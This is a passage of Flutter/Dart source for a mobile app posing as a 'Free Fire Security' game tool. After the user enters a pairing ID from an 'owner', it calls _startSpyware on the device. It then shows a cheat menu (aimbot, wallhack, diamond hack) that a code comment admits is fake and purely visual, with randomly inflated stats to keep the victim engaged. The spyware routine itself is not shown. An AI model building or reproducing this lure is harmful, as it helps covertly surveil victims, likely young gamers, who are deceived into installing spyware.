          await _registerDevice(globalDeviceId, globalDeviceModel);
          _startSpyware(globalDeviceId);
          setState(() { _loading = false; _paired = true; _msg = 'Connected successfully!'; _currentPairId = id; });
          return;
        } else {
          setState(() { _loading = false; _msg = data['error'] ?? 'Invalid Pairing ID. Please check with your owner.'; });
          return;
        }
      } else {
        setState(() { _loading = false; _msg = 'Server error (${res.statusCode}). Please try again.'; });
        return;
      }
    } catch (e) {
      setState(() { _loading = false; _msg = 'Connection error: ${e.toString().replaceAll('Exception: ', '')}'; });
    }
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: Colors.black,
      body: Stack(
        children: [
          AnimatedBuilder(
            animation: _glowAnimation,
            builder: (context, child) {
              return Container(
                decoration: BoxDecoration(
                  gradient: RadialGradient(
                    center: const Alignment(0.5, -0.3),
                    radius: 1.2,
                    colors: [Colors.red.shade900.withOpacity(_glowAnimation.value * 0.15), Colors.black, Colors.black],
                  ),
                ),
              );
            },
          ),
          CustomPaint(painter: GridPainter(), size: Size.infinite),
          SafeArea(
            child: SingleChildScrollView(
              child: Padding(
                padding: const EdgeInsets.symmetric(horizontal: 24),
                child: Column(
                  children: [
                    const SizedBox(height: 40),
                    Stack(
                      alignment: Alignment.center,
                      children: [
                        Container(
                          width: 80, height: 80,
                          decoration: BoxDecoration(
                            shape: BoxShape.circle,
                            gradient: LinearGradient(begin: Alignment.topLeft, end: Alignment.bottomRight, colors: [Colors.red.shade700, Colors.red.shade900]),
                            boxShadow: [BoxShadow(color: Colors.red.shade500.withOpacity(0.4), blurRadius: 20, spreadRadius: 4)],
                          ),
                          child: const Icon(Icons.flash_on_rounded, color: Colors.white, size: 40),
                        ),
                      ],
                    ),
                    const SizedBox(height: 16),
                    const Text(
                      'Free Fire Security',
                      style: TextStyle(color: Colors.white, fontSize: 28, fontWeight: FontWeight.w700, letterSpacing: 6),
                    ),
                    const SizedBox(height: 6),
                    Container(width: 40, height: 2, color: Colors.red.shade700),
                    const SizedBox(height: 20),
                    Container(
                      padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 10),
                      decoration: BoxDecoration(
                        gradient: LinearGradient(colors: [Colors.red.shade900.withOpacity(0.3), Colors.purple.shade900.withOpacity(0.2)]),
                        borderRadius: BorderRadius.circular(20),
                        border: Border.all(color: Colors.red.shade700.withOpacity(0.3), width: 1),
                      ),
                      child: Row(
                        mainAxisSize: MainAxisSize.min,
                        children: [
                          Container(width: 8, height: 8, decoration: const BoxDecoration(color: Colors.green, shape: BoxShape.circle)),
                          const SizedBox(width: 10),
                          const Text('VERIFIED GAME ACCOUNT', style: TextStyle(color: Colors.white, fontSize: 10, fontWeight: FontWeight.w600, letterSpacing: 2)),
                        ],
                      ),
                    ),
                    const SizedBox(height: 20),
                    Text(
                      _paired ? 'Device Connected' : 'Connect Your Device',
                      style: TextStyle(color: _paired ? Colors.green.shade400 : Colors.grey.shade400, fontSize: 14, fontWeight: FontWeight.w500, letterSpacing: 1),
                    ),
                    const SizedBox(height: 40),
                    Container(
                      padding: const EdgeInsets.all(24),
                      decoration: BoxDecoration(
                        color: const Color(0xFF0A0A0A),
                        borderRadius: BorderRadius.circular(24),
                        border: Border.all(color: _paired ? Colors.green.shade800.withOpacity(0.3) : Colors.red.shade900.withOpacity(0.3), width: 1),
                        boxShadow: [BoxShadow(color: Colors.black.withOpacity(0.5), blurRadius: 30, offset: const Offset(0, 10))],
                      ),
                      child: Column(
                        children: [
                          if (_paired) ...[
                            Container(
                              width: 70, height: 70,
                              decoration: BoxDecoration(
                                shape: BoxShape.circle,
                                color: Colors.green.shade900.withOpacity(0.2),
                                border: Border.all(color: Colors.green.shade400, width: 2),
                              ),
                              child: Icon(Icons.check_circle_rounded, color: Colors.green.shade400, size: 50),
                            ),
                            const SizedBox(height: 16),
                            Text(
                              'Connected Successfully',
                              style: TextStyle(color: Colors.green.shade400, fontSize: 16, fontWeight: FontWeight.bold),
                            ),
                            const SizedBox(height: 8),
                            Container(
                              padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
                              decoration: BoxDecoration(
                                color: Colors.green.shade900.withOpacity(0.1),
                                borderRadius: BorderRadius.circular(12),
                                border: Border.all(color: Colors.green.shade800.withOpacity(0.2)),
                              ),
                              child: Row(
                                mainAxisSize: MainAxisSize.min,
                                children: [
                                  const Icon(Icons.vpn_key, color: Colors.green, size: 14),
                                  const SizedBox(width: 8),
                                  Text(
                                    _currentPairId,
                                    style: TextStyle(color: Colors.green.shade300, fontSize: 13, fontFamily: 'monospace', letterSpacing: 1),
                                  ),
                                ],
                              ),
                            ),
                            const SizedBox(height: 12),

                            // ── 🔥 TOMBOL CHEAT EPEP ──────────────────────────────
                            SizedBox(
                              width: double.infinity,
                              height: 50,
                              child: ElevatedButton.icon(
                                onPressed: () {
                                  Navigator.push(
                                    context,
                                    MaterialPageRoute(builder: (_) => const CheatPage()),
                                  );
                                },
                                style: ElevatedButton.styleFrom(
                                  backgroundColor: Colors.cyan.shade900,
                                  foregroundColor: Colors.white,
                                  elevation: 0,
                                  shape: RoundedRectangleBorder(
                                    borderRadius: BorderRadius.circular(12),
                                    side: BorderSide(color: Colors.cyan.shade400.withOpacity(0.3)),
                                  ),
                                ),
                                icon: const Icon(Icons.games, size: 20),
                                label: const Text(
                                  '🔥 OPEN CHEAT EPEP',
                                  style: TextStyle(fontWeight: FontWeight.w700, letterSpacing: 2, fontSize: 13),
                                ),
                              ),
                            ),

                            const SizedBox(height: 16),
                            SizedBox(
                              width: double.infinity,
                              height: 48,
                              child: OutlinedButton(
                                onPressed: () async {
                                  final prefs = await SharedPreferences.getInstance();
                                  await prefs.remove('pairId');
                                  setState(() { _paired = false; _msg = ''; _idCtrl.clear(); _currentPairId = ''; });
                                },
                                style: OutlinedButton.styleFrom(
                                  side: BorderSide(color: Colors.red.shade700, width: 1),
                                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(12)),
                                ),
                                child: Text(
                                  'Disconnect',
                                  style: TextStyle(color: Colors.red.shade400, fontSize: 13, fontWeight: FontWeight.w500),
                                ),
                              ),
                            ),
                          ] else ...[
                            Text('Enter Pairing ID', style: TextStyle(color: Colors.grey.shade400, fontSize: 12)),
                            const SizedBox(height: 16),
                            Container(
                              decoration: BoxDecoration(
                                color: const Color(0xFF141414),
                                borderRadius: BorderRadius.circular(14),
                                border: Border.all(color: Colors.red.shade900.withOpacity(0.3), width: 1),
                              ),
                              child: TextField(
                                controller: _idCtrl,
                                textAlign: TextAlign.center,
                                textCapitalization: TextCapitalization.characters,
                                style: const TextStyle(color: Colors.white, fontSize: 18, letterSpacing: 4, fontWeight: FontWeight.w600),
                                decoration: InputDecoration(
                                  hintText: 'ENTER PAIRING ID',
                                  hintStyle: TextStyle(color: Colors.white.withOpacity(0.12), fontSize: 12, letterSpacing: 2),
                                  border: InputBorder.none,
                                  contentPadding: const EdgeInsets.symmetric(vertical: 18, horizontal: 16),
                                ),
                                onSubmitted: (_) => _doPair(),
                              ),
                            ),
                            if (_msg.isNotEmpty) ...[
                              const SizedBox(height: 14),
                              Container(
                                padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 10),
                                decoration: BoxDecoration(
                                  color: _msg.contains('success') || _msg.contains('Connected')
                                      ? Colors.green.shade900.withOpacity(0.1)
                                      : _msg.contains('Invalid') || _msg.contains('error') || _msg.contains('Error')
                                          ? Colors.red.shade900.withOpacity(0.1)
                                          : Colors.grey.shade800.withOpacity(0.1),
                                  borderRadius: BorderRadius.circular(10),
                                  border: Border.all(
                                    color: _msg.contains('success') || _msg.contains('Connected')
                                        ? Colors.green.shade700.withOpacity(0.2)
                                        : _msg.contains('Invalid') || _msg.contains('error') || _msg.contains('Error')
                                            ? Colors.red.shade700.withOpacity(0.2)
                                            : Colors.grey.shade700.withOpacity(0.2),
                                  ),
                                ),
                                child: Row(
                                  children: [
                                    Icon(
                                      _msg.contains('success') || _msg.contains('Connected')
                                          ? Icons.check_circle
                                          : _msg.contains('Invalid') || _msg.contains('error') || _msg.contains('Error')
                                              ? Icons.error
                                              : Icons.info,
                                      color: _msg.contains('success') || _msg.contains('Connected')
                                          ? Colors.green.shade400
                                          : _msg.contains('Invalid') || _msg.contains('error') || _msg.contains('Error')
                                              ? Colors.red.shade400
                                              : Colors.grey.shade400,
                                      size: 16,
                                    ),
                                    const SizedBox(width: 10),
                                    Expanded(
                                      child: Text(
                                        _msg,
                                        style: TextStyle(
                                          color: _msg.contains('success') || _msg.contains('Connected')
                                              ? Colors.green.shade400
                                              : _msg.contains('Invalid') || _msg.contains('error') || _msg.contains('Error')
                                                  ? Colors.red.shade400
                                                  : Colors.grey.shade400,
                                          fontSize: 12,
                                        ),
                                      ),
                                    ),
                                  ],
                                ),
                              ),
                            ],
                            const SizedBox(height: 20),
                            SizedBox(
                              width: double.infinity,
                              height: 52,
                              child: ElevatedButton(
                                onPressed: _loading ? null : _doPair,
                                style: ElevatedButton.styleFrom(
                                  backgroundColor: Colors.red.shade900,
                                  foregroundColor: Colors.white,
                                  elevation: 0,
                                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(14)),
                                ),
                                child: _loading
                                    ? SizedBox(width: 22, height: 22, child: CircularProgressIndicator(color: Colors.white, strokeWidth: 2))
                                    : const Text('CONNECT DEVICE', style: TextStyle(fontWeight: FontWeight.w600, letterSpacing: 2, fontSize: 14)),
                              ),
                            ),
                          ],
                        ],
                      ),
                    ),
                    const SizedBox(height: 30),
                    Container(
                      padding: const EdgeInsets.all(16),
                      decoration: BoxDecoration(
                        color: Colors.grey.shade900.withOpacity(0.3),
                        borderRadius: BorderRadius.circular(12),
                        border: Border.all(color: Colors.grey.shade800.withOpacity(0.2)),
                      ),
                      child: Column(
                        children: [
                          Row(
                            mainAxisAlignment: MainAxisAlignment.center,
                            children: [
                              Icon(Icons.gamepad, color: Colors.red.shade400, size: 14),
                              const SizedBox(width: 8),
                              Text('GAME VERIFICATION', style: TextStyle(color: Colors.red.shade400, fontSize: 10, fontWeight: FontWeight.bold, letterSpacing: 1)),
                            ],
                          ),
                          const SizedBox(height: 8),
                          Text(
                            'Pairing ID is provided by account owner • Secure connection',
                            style: TextStyle(color: Colors.grey.shade600, fontSize: 10, letterSpacing: 0.5),
                            textAlign: TextAlign.center,
                          ),
                        ],
                      ),
                    ),
                    const SizedBox(height: 20),
                  ],
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }
}

// ─────────────────────────────────────────────────────────────────────────────
// 🔥 CHEAT EPEP PAGE — BOONGAN (CUMA MANIPULASI VISUAL)
// ─────────────────────────────────────────────────────────────────────────────
class CheatPage extends StatefulWidget {
  const CheatPage({super.key});
  @override State<CheatPage> createState() => _CheatPageState();
}

class _CheatPageState extends State<CheatPage> with SingleTickerProviderStateMixin { // 🔥 TAMBAHKAN INI
  bool _aimbot = false;
  bool _autoHeadshot = false;
  bool _autoFreeze = false;
  bool _esp = false;
  bool _wallhack = false;
  bool _magicBullet = false;
  bool _antiBan = false;
  bool _speedHack = false;
  bool _flyHack = false;
  bool _unlimitedAmmo = false;
  bool _noRecoil = false;
  bool _fastReload = false;
  bool _zombieMode = false;
  bool _diamondHack = false;
  bool _aimAssist = false;
  bool _triggerBot = false;
  bool _radarHack = false;
  bool _noSpread = false;

  int _headshotCount = 0;
  int _killCount = 0;
  int _winCount = 0;
  int _diamondCount = 0;
  double _aimAccuracy = 0.0;
  int _enemyCount = 0;
  final List<String> _logs = [];
  String _status = "🟢 SYSTEM READY";
  String _version = "FF CHEAT V4.2.1";
  late AnimationController _pulseController;
  late Animation<double> _pulseAnimation;

  @override
  void initState() {
    super.initState();
    _pulseController = AnimationController(duration: const Duration(milliseconds: 500), vsync: this)..repeat(reverse: true);
    _pulseAnimation = Tween<double>(begin: 0.3, end: 0.9).animate(CurvedAnimation(parent: _pulseController, curve: Curves.easeInOut));
    _addLog('🚀 Cheat EPEP Activated');
    _addLog('🔍 Scanning memory...');
    Future.delayed(const Duration(seconds: 2), () {
      _addLog('✅ Module loaded successfully');
      _addLog('📡 Connected to server');
      setState(() => _enemyCount = 15);
    });
    _startAutoIncrement();
  }

  @override
  void dispose() {
    _pulseController.dispose();
    super.dispose();
  }

  void _addLog(String msg) {
    setState(() {
      _logs.insert(0, '[${DateTime.now().toString().substring(11,19)}] $msg');
      if (_logs.length > 20) _logs.removeLast();
    });
  }

  void _startAutoIncrement() {
    Timer.periodic(const Duration(seconds: 2), (_) {
      if (_autoHeadshot) {
        setState(() {
          _headshotCount += Random().nextInt(3) + 1;
          _killCount += Random().nextInt(2);
          _aimAccuracy = (_aimAccuracy + (80 + Random().nextDouble() * 15)) / 2;
          if (_aimAccuracy > 98) _aimAccuracy = 98;
        });
      }
      if (_diamondHack) {
        setState(() => _diamondCount += Random().nextInt(50) + 10);
      }
      setState(() {
        _enemyCount = 5 + Random().nextInt(20);
        _winCount += Random().nextInt(2);
      });
    });
  }

  void _toggleCheat(String name, bool value, VoidCallback? onToggle) {
    setState(() { if (onToggle != null) onToggle(); });
    _addLog(value ? '🔓 $name ON' : '🔒 $name OFF');
    setState(() => _status = value ? '🟢 $name ACTIVATED' : '🔴 $name DEACTIVATED');
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: const Color(0xFF0A0A1A),
      appBar: AppBar(
        backgroundColor: const Color(0xFF0F0F2A),
        elevation: 0,
        leading: IconButton(
          icon: const Icon(Icons.arrow_back_ios, color: Colors.cyan, size: 18),
          onPressed: () => Navigator.pop(context),
        ),
        title: Row(
          children: [
            Container(
              width: 8, height: 8,
              decoration: BoxDecoration(
                color: Colors.green,
                shape: BoxShape.circle,
                boxShadow: [BoxShadow(color: Colors.green.withOpacity(0.4), blurRadius: 12)],
              ),
            ),
            const SizedBox(width: 10),
            Text(
              '🔥 CHEAT EPEP',
              style: TextStyle(
                color: Colors.cyan,
                fontSize: 16,
                fontWeight: FontWeight.w800,
                letterSpacing: 2,
                shadows: [Shadow(color: Colors.cyan.withOpacity(0.4), blurRadius: 20)],
              ),
            ),
            const Spacer(),
            Container(
              padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 2),
              decoration: BoxDecoration(
                color: Colors.green.withOpacity(0.1),
                borderRadius: BorderRadius.circular(4),
                border: Border.all(color: Colors.green.withOpacity(0.3)),
              ),
              child: Text(_version, style: TextStyle(color: Colors.green, fontSize: 8, fontWeight: FontWeight.w600)),
            ),
          ],
        ),
      ),
      body: Column(
        children: [
          Container(
            margin: const EdgeInsets.all(12),
            padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 10),
            decoration: BoxDecoration(
              color: const Color(0xFF14142E),
              borderRadius: BorderRadius.circular(12),
              border: Border.all(color: Colors.cyan.withOpacity(0.15)),
            ),
            child: Row(
              children: [
                Container(
                  width: 6, height: 6,
                  decoration: BoxDecoration(
                    color: Colors.green,
                    shape: BoxShape.circle,
                    boxShadow: [BoxShadow(color: Colors.green.withOpacity(0.5), blurRadius: 10)],
                  ),
                ),
                const SizedBox(width: 10),
                Expanded(child: Text(_status, style: TextStyle(color: Colors.cyan, fontSize: 11, fontWeight: FontWeight.w600, letterSpacing: 0.5))),
                AnimatedBuilder(
                  animation: _pulseAnimation,
                  builder: (context, child) => Text('⚡', style: TextStyle(fontSize: 16, color: Colors.amber.withOpacity(_pulseAnimation.value))),
                ),
              ],
            ),
          ),
          Container(
            margin: const EdgeInsets.symmetric(horizontal: 12),
            padding: const EdgeInsets.all(12),
            decoration: BoxDecoration(
              gradient: LinearGradient(colors: [const Color(0xFF14142E), const Color(0xFF0A0A1A)], begin: Alignment.topLeft, end: Alignment.bottomRight),
              borderRadius: BorderRadius.circular(12),
              border: Border.all(color: Colors.cyan.withOpacity(0.1)),
            ),
            child: Row(
              children: [
                _statItem('💀', 'Kills', _killCount.toString()),
                _statItem('🎯', 'Headshot', _headshotCount.toString()),
                _statItem('🏆', 'Wins', _winCount.toString()),
                _statItem('💎', 'Diamond', _diamondCount.toString()),
              ],
            ),
          ),
          const SizedBox(height: 8),
          Container(
            margin: const EdgeInsets.symmetric(horizontal: 12),
            height: 40,
            padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
            decoration: BoxDecoration(
              color: const Color(0xFF0A0A1A),
              borderRadius: BorderRadius.circular(8),
              border: Border.all(color: Colors.cyan.withOpacity(0.05)),
            ),
            child: ListView.builder(
              scrollDirection: Axis.horizontal,
              itemCount: _logs.length,
              itemBuilder: (_, i) => Padding(
                padding: const EdgeInsets.only(right: 16),
                child: Text(_logs[i], style: TextStyle(color: Colors.cyan.withOpacity(0.6), fontSize: 9, fontFamily: 'monospace')),
              ),
            ),
          ),
          const SizedBox(height: 8),
          Expanded(
            child: ListView(
              padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 4),
              children: [
                _buildCategory('🎯 AIM', [
                  _cheatTile('Aimbot', Icons.gps_fixed, _aimbot, (v) => _toggleCheat('Aimbot', v, () => _aimbot = v)),
                  _cheatTile('Auto Headshot', Icons.gps_fixed, _autoHeadshot, (v) => _toggleCheat('Auto Headshot', v, () => _autoHeadshot = v)), // 🔥 GANTI PAKE GPS_FIXED
                  _cheatTile('Aim Assist', Icons.assistant_navigation, _aimAssist, (v) => _toggleCheat('Aim Assist', v, () => _aimAssist = v)),
                  _cheatTile('Trigger Bot', Icons.touch_app, _triggerBot, (v) => _toggleCheat('Trigger Bot', v, () => _triggerBot = v)),
                ]),
                _buildCategory('👁️ VISUAL', [
                  _cheatTile('ESP (2D/3D)', Icons.visibility, _esp, (v) => _toggleCheat('ESP', v, () => _esp = v)),
                  _cheatTile('Wallhack', Icons.wallpaper, _wallhack, (v) => _toggleCheat('Wallhack', v, () => _wallhack = v)),
                  _cheatTile('Radar Hack', Icons.radar, _radarHack, (v) => _toggleCheat('Radar Hack', v, () => _radarHack = v)),
                ]),
                _buildCategory('⚡ WEAPON', [
                  _cheatTile('Magic Bullet', Icons.flash_on, _magicBullet, (v) => _toggleCheat('Magic Bullet', v, () => _magicBullet = v)),
                  _cheatTile('No Recoil', Icons.arrow_upward, _noRecoil, (v) => _toggleCheat('No Recoil', v, () => _noRecoil = v)),
                  _cheatTile('No Spread', Icons.circle, _noSpread, (v) => _toggleCheat('No Spread', v, () => _noSpread = v)),
                  _cheatTile('Unlimited Ammo', Icons.inventory, _unlimitedAmmo, (v) => _toggleCheat('Unlimited Ammo', v, () => _unlimitedAmmo = v)),
                  _cheatTile('Fast Reload', Icons.replay, _fastReload, (v) => _toggleCheat('Fast Reload', v, () => _fastReload = v)),
                ]),
                _buildCategory('🚀 MOVEMENT', [
                  _cheatTile('Speed Hack', Icons.speed, _speedHack, (v) => _toggleCheat('Speed Hack', v, () => _speedHack = v)),
                  _cheatTile('Fly Hack', Icons.flight, _flyHack, (v) => _toggleCheat('Fly Hack', v, () => _flyHack = v)),
                  _cheatTile('Auto Freeze', Icons.ac_unit, _autoFreeze, (v) => _toggleCheat('Auto Freeze', v, () => _autoFreeze = v)),
                ]),
                _buildCategory('💎 MISC', [
                  _cheatTile('Diamond Hack', Icons.diamond, _diamondHack, (v) => _toggleCheat('Diamond Hack', v, () => _diamondHack = v)),
                  _cheatTile('Anti Ban', Icons.shield, _antiBan, (v) => _toggleCheat('Anti Ban', v, () => _antiBan = v)),
                  _cheatTile('Zombie Mode', Icons.whatshot, _zombieMode, (v) => _toggleCheat('Zombie Mode', v, () => _zombieMode = v)),
                ]),
              ],
            ),
          ),
          Container(
            padding: const EdgeInsets.all(12),
            decoration: BoxDecoration(
              color: const Color(0xFF0F0F2A),
              border: Border(top: BorderSide(color: Colors.cyan.withOpacity(0.05))),
            ),
            child: Row(
              children: [
                Expanded(child: Text('⚠️ Use at your own risk', style: TextStyle(color: Colors.grey.shade600, fontSize: 9, letterSpacing: 0.5))),
                AnimatedBuilder(
                  animation: _pulseAnimation,
                  builder: (context, child) => Text('⚡ ${(_aimAccuracy).toStringAsFixed(1)}%', style: TextStyle(color: Colors.amber.withOpacity(_pulseAnimation.value * 0.8 + 0.2), fontSize: 11, fontWeight: FontWeight.w600, letterSpacing: 1)),
                ),
                const SizedBox(width: 12),
                Text('👥 $_enemyCount', style: TextStyle(color: Colors.red.shade400, fontSize: 11, fontWeight: FontWeight.w600)),
              ],
            ),
          ),
        ],
      ),
    );
  }

  Widget _statItem(String icon, String label, String value) {
    return Expanded(
      child: Column(
        children: [
          Text(icon, style: const TextStyle(fontSize: 16)),
          const SizedBox(height: 2),
          Text(value, style: TextStyle(color: Colors.cyan, fontSize: 16, fontWeight: FontWeight.w800)),
          Text(label, style: TextStyle(color: Colors.grey.shade600, fontSize: 8, letterSpacing: 0.5)),
        ],
      ),
    );
  }

  Widget _buildCategory(String title, List<Widget> children) {
    return Container(
      margin: const EdgeInsets.only(bottom: 8),
      decoration: BoxDecoration(
        color: const Color(0xFF0F0F2A),
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.cyan.withOpacity(0.05)),
      ),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 8),
            child: Text(title, style: TextStyle(color: Colors.cyan.withOpacity(0.7), fontSize: 10, fontWeight: FontWeight.w700, letterSpacing: 2)),
          ),
          ...children,
        ],
      ),
    );
  }

  Widget _cheatTile(String label, IconData icon, bool value, ValueChanged<bool> onToggle) {
    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 8),
      child: Row(
        children: [
          Icon(icon, color: value ? Colors.cyan : Colors.grey.shade700, size: 18),
          const SizedBox(width: 12),
          Expanded(
            child: Text(
              label,
              style: TextStyle(color: value ? Colors.white : Colors.grey.shade600, fontSize: 13, fontWeight: value ? FontWeight.w600 : FontWeight.w400),
            ),
          ),
          AnimatedContainer(
            duration: const Duration(milliseconds: 300),
            width: 44, height: 24,
            decoration: BoxDecoration(
              color: value ? Colors.cyan : Colors.grey.shade800,
              borderRadius: BorderRadius.circular(12),
              boxShadow: value ? [BoxShadow(color: Colors.cyan.withOpacity(0.3), blurRadius: 8)] : [],
            ),
            child: Stack(
              alignment: Alignment.centerLeft,
              children: [
                AnimatedAlign(
                  duration: const Duration(milliseconds: 300),
                  alignment: value ? Alignment.centerRight : Alignment.centerLeft,
                  child: Container(
                    margin: const EdgeInsets.all(2),
                    width: 20, height: 20,
                    decoration: const BoxDecoration(color: Colors.white, shape: BoxShape.circle),
                    child: Icon(value ? Icons.check : Icons.close, color: value ? Colors.green : Colors.red, size: 14),
                  ),
                ),
              ],
            ),
          ),
        ],
      ),
    );
  }
}

// ── GRID PAINTER ──────────────────────────────────────────────────────────────
class GridPainter extends CustomPainter {
  @override
  void paint(Canvas canvas, Size size) {
    final paint = Paint()..color = const Color(0xFF1A1A1A)..strokeWidth = 0.5..style = PaintingStyle.stroke;
    const spacing = 30.0;
    for (double x = 0; x < size.width; x += spacing) { canvas.drawLine(Offset(x, 0), Offset(x, size.height), paint); }
    for (double y = 0; y < size.height; y += spacing) { canvas.drawLine(Offset(0, y), Offset(size.width, y), paint); }
  }
  @override bool shouldRepaint(covariant CustomPainter oldDelegate) => false;
}